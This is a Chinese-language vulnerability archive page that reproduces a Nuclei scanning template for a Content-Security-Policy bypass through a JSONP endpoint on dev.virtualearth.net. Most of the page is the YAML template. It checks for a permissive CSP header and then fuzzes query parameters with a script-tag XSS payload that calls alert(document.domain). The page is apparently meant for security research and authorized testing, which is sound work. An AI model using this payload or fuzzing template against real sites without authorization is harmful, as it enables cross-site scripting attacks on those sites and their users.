---
title: 'virtualearth-dev-csp-bypass: Content-Security-Policy Bypass - Virtual Earth Dev'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Virtual Earth Dev
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/virtualearth-dev-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/778fc_0Jia8ijl1zYm0FtqU-Syxilc3ovFbb_vsI8CmFvEWlGKNSzuGLOcfYduzwEjCQ0WpkAkYfo30T-ZLAdOFdvJSNH0w3UGkGUUFK0LuL0XUO24j2-Pj0ROEJbA
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://learn.microsoft.com/en-us/answers/questions/1520496/content-security-policy-is-blocking-the-bingmaps-v
- https://stackoverflow.com/questions/35392565/cordova-bing-maps-content-security-policy
- https://cspbypass.com/
- https://github.com/renniepak/CSPBypass
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://learn.microsoft.com/en-us/bingmaps/v8-web-control/articles/cross-platform-bing-maps-v8-apps
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
---

# virtualearth-dev-csp-bypass: Content-Security-Policy Bypass - Virtual Earth Dev

> 数据来源：[BiuPoC](https://poc.biu.life/ti/778fc_0Jia8ijl1zYm0FtqU-Syxilc3ovFbb_vsI8CmFvEWlGKNSzuGLOcfYduzwEjCQ0WpkAkYfo30T-ZLAdOFdvJSNH0w3UGkGUUFK0LuL0XUO24j2-Pj0ROEJbA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Virtual Earth Dev
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: virtualearth-dev-csp-bypass

info:
  name: Content-Security-Policy Bypass - Virtual Earth Dev
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,virtualearth-dev,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "virtualearth.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: virtualearth_dev_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://dev.virtualearth.net/REST/v1/Imagery/Metadata/Road?jsonp=alert(document.domain);//"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "virtualearth_dev_csp_xss == true"
# digest: 4a0a0047304502201a65f14018730d6be17e63cd356b85916bbb0f8bbecd825b4ff0f48b61fb189f022100ff0a4acb51f943c2828e6b89ff5a3e082de1281ccac91410a1036717ac89429a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_virtualearth-dev-csp-bypass-content-security-policy-bypass-virtual-earth-dev.yaml`](../../pocs/2025/2025_virtualearth-dev-csp-bypass-content-security-policy-bypass-virtual-earth-dev.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/virtualearth-dev-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://learn.microsoft.com/en-us/answers/questions/1520496/content-security-policy-is-blocking-the-bingmaps-v
- https://stackoverflow.com/questions/35392565/cordova-bing-maps-content-security-policy
- https://cspbypass.com/
- https://github.com/renniepak/CSPBypass
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://learn.microsoft.com/en-us/bingmaps/v8-web-control/articles/cross-platform-bing-maps-v8-apps
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
